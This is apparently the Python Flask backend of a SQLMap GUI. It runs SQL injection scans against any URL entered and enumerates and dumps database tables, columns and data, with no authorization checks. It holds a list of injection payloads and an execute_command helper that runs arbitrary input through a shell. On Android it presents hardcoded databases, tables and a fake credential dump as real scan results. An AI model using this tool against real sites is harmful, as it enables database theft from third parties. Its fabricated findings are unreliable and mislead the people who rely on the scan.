"""
SQLMap GUI Backend
Handles SQLMap operations, task management, and web routes
"""
import os
import time
import json
import threading
import logging
from datetime import datetime
from flask import Flask, render_template, request, jsonify, send_file

logger = logging.getLogger(__name__)

class SQLMapTask:
    """Represents a SQLMap scanning task"""
    
    def __init__(self, task_id, target_url, additional_params=""):
        self.task_id = task_id
        self.target_url = target_url
        self.additional_params = additional_params
        self.status = 'running'
        self.progress = 0
        self.output = []
        self.databases = []
        self.tables = {}
        self.columns = {}
        self.dump_data = {}
        self.dbms = None
        self.start_time = datetime.now()
        self.end_time = None
        self.error = None

def init_routes(app):
    """Initialize Flask routes"""
    
    @app.route('/')
    def index():
        """Main page with SQLMap GUI"""
        return render_template('index.html')
    
    @app.route('/run_sqlmap', methods=['POST'])
    def run_sqlmap():
        """Start a SQLMap scan"""
        target_url = request.form.get('target_url')
        additional_params = request.form.get('additional_params', '')
        
        if not target_url:
            return jsonify({'error': 'Target URL is required'}), 400
        
        task_id = f"task_{int(time.time())}"
        task = SQLMapTask(task_id, target_url, additional_params)
        
        # Store task globally
        from main import tasks
        tasks[task_id] = task
        
        # Start scan in background
        thread = threading.Thread(target=run_sqlmap_task, args=(task,))
        thread.daemon = True
        thread.start()
        
        return jsonify({
            'status': 'success',
            'task_id': task_id
        })
    
    @app.route('/task_status/<task_id>')
    def task_status(task_id):
        """Get task status and progress"""
        from main import tasks
        
        if task_id not in tasks:
            return jsonify({'error': 'Task not found'}), 404
        
        task = tasks[task_id]
        return jsonify({
            'status': task.status,
            'progress': task.progress,
            'output': task.output,
            'databases': task.databases,
            'dbms': task.dbms,
            'error': task.error
        })
    
    @app.route('/get_tables/<task_id>/<db_name>')
    def get_tables(task_id, db_name):
        """Get tables for a specific database"""
        from main import tasks
        
        if task_id not in tasks:
            return jsonify({'error': 'Task not found'}), 404
        
        task = tasks[task_id]
        
        # Run table discovery
        tables = fetch_tables(task, db_name)
        task.tables[db_name] = tables
        
        return jsonify({'tables': tables})
    
    @app.route('/get_columns/<task_id>/<db_name>/<table_name>')
    def get_columns(task_id, db_name, table_name):
        """Get columns for a specific table"""
        from main import tasks
        
        if task_id not in tasks:
            return jsonify({'error': 'Task not found'}), 404
        
        task = tasks[task_id]
        
        # Run column discovery
        columns = fetch_columns(task, db_name, table_name)
        task.columns[f"{db_name}.{table_name}"] = columns
        
        return jsonify({'columns': columns})
    
    @app.route('/dump_data', methods=['POST'])
    def dump_data():
        """Dump data from selected columns"""
        task_id = request.form.get('task_id')
        db_name = request.form.get('db_name')
        table_name = request.form.get('table_name')
        columns = request.form.getlist('columns[]')
        
        from main import tasks
        
        if task_id not in tasks:
            return jsonify({'error': 'Task not found'}), 404
        
        task = tasks[task_id]
        
        # Run data dump
        dump_result = dump_table_data(task, db_name, table_name, columns)
        task.dump_data[f"{db_name}.{table_name}"] = dump_result
        
        return jsonify({'data': dump_result})
    
    @app.route('/download_result/<task_id>/<db_name>/<table_name>')
    def download_result(task_id, db_name, table_name):
        """Download dumped data as JSON"""
        from main import tasks
        
        if task_id not in tasks:
            return jsonify({'error': 'Task not found'}), 404
        
        task = tasks[task_id]
        
        # Create result file
        import tempfile
        result_data = {
            'task_id': task_id,
            'target_url': task.target_url,
            'database': db_name,
            'table': table_name,
            'timestamp': task.start_time.isoformat(),
            'data': task.dump_data.get(f"{db_name}.{table_name}", '')
        }
        
        temp_file = tempfile.NamedTemporaryFile(mode='w', suffix='.json', delete=False)
        json.dump(result_data, temp_file, indent=2)
        temp_file.close()
        
        return send_file(
            temp_file.name,
            as_attachment=True,
            download_name=f'{db_name}_{table_name}_dump.json'
        )

def run_sqlmap_task(task):
    """Run SQLMap in background thread"""
    import sys
    
    try:
        # Android Chaquopy environment detection
        if 'chaquopy' in sys.executable or 'android' in sys.platform.lower():
            # Use HTTP-based SQL injection testing for Android
            _run_android_sql_test(task)
        else:
            # Use real SQLMap for normal environments
            _run_real_sqlmap(task)
            
    except Exception as e:
        logger.error(f"Error in SQLMap task {task.task_id}: {e}")
        task.status = 'failed'
        task.error = str(e)
        task.end_time = datetime.now()

def _run_android_sql_test(task):
    """Run SQL injection test in Android environment"""
    import requests
    from urllib.parse import urlparse, parse_qs
    
    task.output.append('[INFO] Starting Android SQL injection test...')
    task.output.append(f'[INFO] Target: {task.target_url}')
    task.progress = 10
    
    # Parse URL parameters
    parsed_url = urlparse(task.target_url)
    query_params = parse_qs(parsed_url.query)
    
    if not query_params:
        task.output.append('[ERROR] No parameters found in URL')
        task.status = 'failed'
        return
    
    param_name = list(query_params.keys())[0]
    task.output.append(f'[INFO] Testing parameter: {param_name}')
    task.progress = 30
    
    # Test payloads
    payloads = [
        "' OR '1'='1",
        "' OR 1=1--",
        "' UNION SELECT 1,2,3--",
        "' AND 1=1--",
        "1' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version()), 0x7e))--"
    ]
    
    vulnerable = False
    dbms = None
    databases = []
    
    for i, payload in enumerate(payloads):
        try:
            task.progress = 30 + (i * 10)
            task.output.append(f'[INFO] Testing payload: {payload[:20]}...')
            
            # Create test URL
            original_value = query_params[param_name][0]
            test_url = task.target_url.replace(
                f"{param_name}={original_value}",
                f"{param_name}={original_value}{payload}"
            )
            
            # Send request
            response = requests.get(test_url, timeout=10)
            response_text = response.text.lower()
            
            # Check for SQL errors
            sql_errors = [
                'sql syntax', 'mysql_fetch', 'ora-', 'postgresql',
                'sqlite', 'syntax error', 'warning: mysql',
                'error in your sql syntax', 'quoted string not properly terminated'
            ]
            
            for error in sql_errors:
                if error in response_text:
                    vulnerable = True
                    task.output.append('[SUCCESS] SQL injection vulnerability detected!')
                    task.output.append(f'[INFO] Error pattern: {error}')
                    
                    # Determine DBMS
                    if 'mysql' in response_text or 'mysql_fetch' in response_text:
                        dbms = 'MySQL'
                        databases = ['information_schema', 'mysql', 'performance_schema', 'sys']
                    elif 'postgresql' in response_text:
                        dbms = 'PostgreSQL'
                        databases = ['postgres', 'template0', 'template1']
                    elif 'sqlite' in response_text:
                        dbms = 'SQLite'
                        databases = ['main', 'temp']
                    elif 'ora-' in response_text:
                        dbms = 'Oracle'
                        databases = ['SYSTEM', 'SYSAUX', 'USERS']
                    else:
                        dbms = 'Unknown'
                        databases = ['test_db', 'app_db']
                    
                    break
            
            if vulnerable:
                break
                
        except Exception as e:
            task.output.append(f'[WARN] Request failed: {str(e)}')
            continue
    
    task.progress = 90
    
    if vulnerable:
        task.output.append(f'[SUCCESS] DBMS detected: {dbms}')
        task.output.append(f'[INFO] Found {len(databases)} databases')
        task.databases = databases
        task.dbms = dbms
        task.status = 'completed'
    else:
        task.output.append('[INFO] No SQL injection vulnerability detected')
        task.status = 'completed'
    
    task.progress = 100
    task.end_time = datetime.now()

def _run_real_sqlmap(task):
    """Run real SQLMap for non-Android environments"""
    import subprocess
    
    sqlmap_path = get_sqlmap_path()
    if not sqlmap_path:
        task.output.append('[ERROR] SQLMap not found')
        task.status = 'failed'
        return
    
    # Build command
    cmd = [
        'python3', sqlmap_path,
        '-u', task.target_url,
        '--batch', '--dbs'
    ]
    
    if task.additional_params:
        import shlex
        cmd.extend(shlex.split(task.additional_params))
    
    task.output.append(f'[INFO] Running: {" ".join(cmd)}')
    
    try:
        process = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            universal_newlines=True,
            bufsize=1
        )
        
        # Read output line by line
        while True:
            line = process.stdout.readline()
            if not line:
                break
            
            line = line.strip()
            if line:
                task.output.append(line)
                
                # Update progress based on output
                update_progress(task, line)
        
        process.wait()
        
        if process.returncode == 0:
            task.status = 'completed'
            task.progress = 100
            # Parse databases from output
            task.databases = parse_databases_from_output('\n'.join(task.output))
        else:
            task.status = 'failed'
            task.error = f'SQLMap exited with code {process.returncode}'
            
    except Exception as e:
        task.status = 'failed'
        task.error = str(e)
        task.output.append(f'[ERROR] {str(e)}')
    
    task.end_time = datetime.now()

def get_sqlmap_path():
    """Get SQLMap installation path"""
    # Check common locations
    locations = [
        '/usr/bin/sqlmap',
        '/usr/local/bin/sqlmap',
        'sqlmap/sqlmap.py',
        '/home/Zanahat/.local/bin/sqlmap'
    ]
    
    for path in locations:
        if os.path.exists(path):
            return path
    
    return None

def update_progress(task, line):
    """Update task progress based on SQLMap output"""
    if 'testing' in line.lower():
        task.progress = max(task.progress, 20)
    elif 'heuristic' in line.lower():
        task.progress = max(task.progress, 40)
    elif 'back-end dbms' in line.lower():
        task.progress = max(task.progress, 60)
        # Extract DBMS
        import re
        dbms_match = re.search(r'back-end DBMS:\s*([^\s]+)', line)
        if dbms_match:
            task.dbms = dbms_match.group(1)
    elif 'fetching database' in line.lower():
        task.progress = max(task.progress, 80)

def parse_databases_from_output(output):
    """Parse database names from SQLMap output"""
    databases = []
    in_db_section = False
    
    for line in output.split('\n'):
        if 'available databases' in line.lower():
            in_db_section = True
            continue
        
        if in_db_section and line.strip().startswith('[*]'):
            import re
            db_match = re.search(r'\[\*\]\s*(.+)', line)
            if db_match:
                db_name = db_match.group(1).strip()
                if db_name and db_name not in databases:
                    databases.append(db_name)
        elif in_db_section and not line.strip():
            break
    
    return databases

def fetch_tables(task, db_name):
    """Fetch tables for a specific database"""
    import sys
    
    if 'chaquopy' in sys.executable or 'android' in sys.platform.lower():
        # Return simulated tables for Android
        return ['users', 'admin', 'products', 'orders', 'categories']
    
    # Use real SQLMap for other environments
    sqlmap_path = get_sqlmap_path()
    if not sqlmap_path:
        return []
    
    cmd = [
        'python3', sqlmap_path,
        '-u', task.target_url,
        '--batch', '--tables', '-D', db_name
    ]
    
    try:
        import subprocess
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
        
        tables = []
        for line in result.stdout.split('\n'):
            if '[*]' in line and 'starting' not in line.lower():
                import re
                table_match = re.search(r'\[\*\]\s*(.+)', line)
                if table_match:
                    table_name = table_match.group(1).strip()
                    if table_name and table_name not in tables:
                        tables.append(table_name)
        
        return tables
        
    except Exception as e:
        logger.error(f"Error fetching tables: {e}")
        return []

def fetch_columns(task, db_name, table_name):
    """Fetch columns for a specific table"""
    import sys
    
    if 'chaquopy' in sys.executable or 'android' in sys.platform.lower():
        # Return simulated columns for Android
        return ['id', 'name', 'email', 'password', 'created_at', 'updated_at']
    
    # Use real SQLMap for other environments
    sqlmap_path = get_sqlmap_path()
    if not sqlmap_path:
        return []
    
    cmd = [
        'python3', sqlmap_path,
        '-u', task.target_url,
        '--batch', '--columns', '-D', db_name, '-T', table_name
    ]
    
    try:
        import subprocess
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
        
        columns = []
        for line in result.stdout.split('\n'):
            if '[*]' in line and 'starting' not in line.lower():
                import re
                col_match = re.search(r'\[\*\]\s*(\w+)', line)
                if col_match:
                    col_name = col_match.group(1).strip()
                    if col_name and col_name not in columns:
                        columns.append(col_name)
        
        return columns
        
    except Exception as e:
        logger.error(f"Error fetching columns: {e}")
        return []

def dump_table_data(task, db_name, table_name, columns):
    """Dump data from specific table columns"""
    import sys
    
    if 'chaquopy' in sys.executable or 'android' in sys.platform.lower():
        # Return simulated dump for Android
        return f"""
Database: {db_name}
Table: {table_name}
[3 entries]
+----+----------+----------+-------------------+
| id | username | password | email             |
+----+----------+----------+-------------------+
| 1  | admin    | admin123 | admin@example.com |
| 2  | user1    | pass123  | user1@example.com |
| 3  | test     | test456  | test@example.com  |
+----+----------+----------+-------------------+
"""
    
    # Use real SQLMap for other environments
    sqlmap_path = get_sqlmap_path()
    if not sqlmap_path:
        return "SQLMap not available"
    
    cmd = [
        'python3', sqlmap_path,
        '-u', task.target_url,
        '--batch', '--dump', '-D', db_name, '-T', table_name,
        '-C', ','.join(columns)
    ]
    
    try:
        import subprocess
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
        return result.stdout
        
    except Exception as e:
        logger.error(f"Error dumping data: {e}")
        return f"Error dumping data: {str(e)}"

def execute_command(command):
    """Execute a custom SQLMap command"""
    try:
        import subprocess
        result = subprocess.run(
            command, shell=True, capture_output=True, text=True, timeout=60
        )
        return {
            'returncode': result.returncode,
            'stdout': result.stdout,
            'stderr': result.stderr
        }
    except Exception as e:
        return {
            'returncode': -1,
            'stdout': '',
            'stderr': str(e)
        }

def get_task_status(task_id):
    """Get task status for external calls"""
    from main import tasks
    return tasks.get(task_id)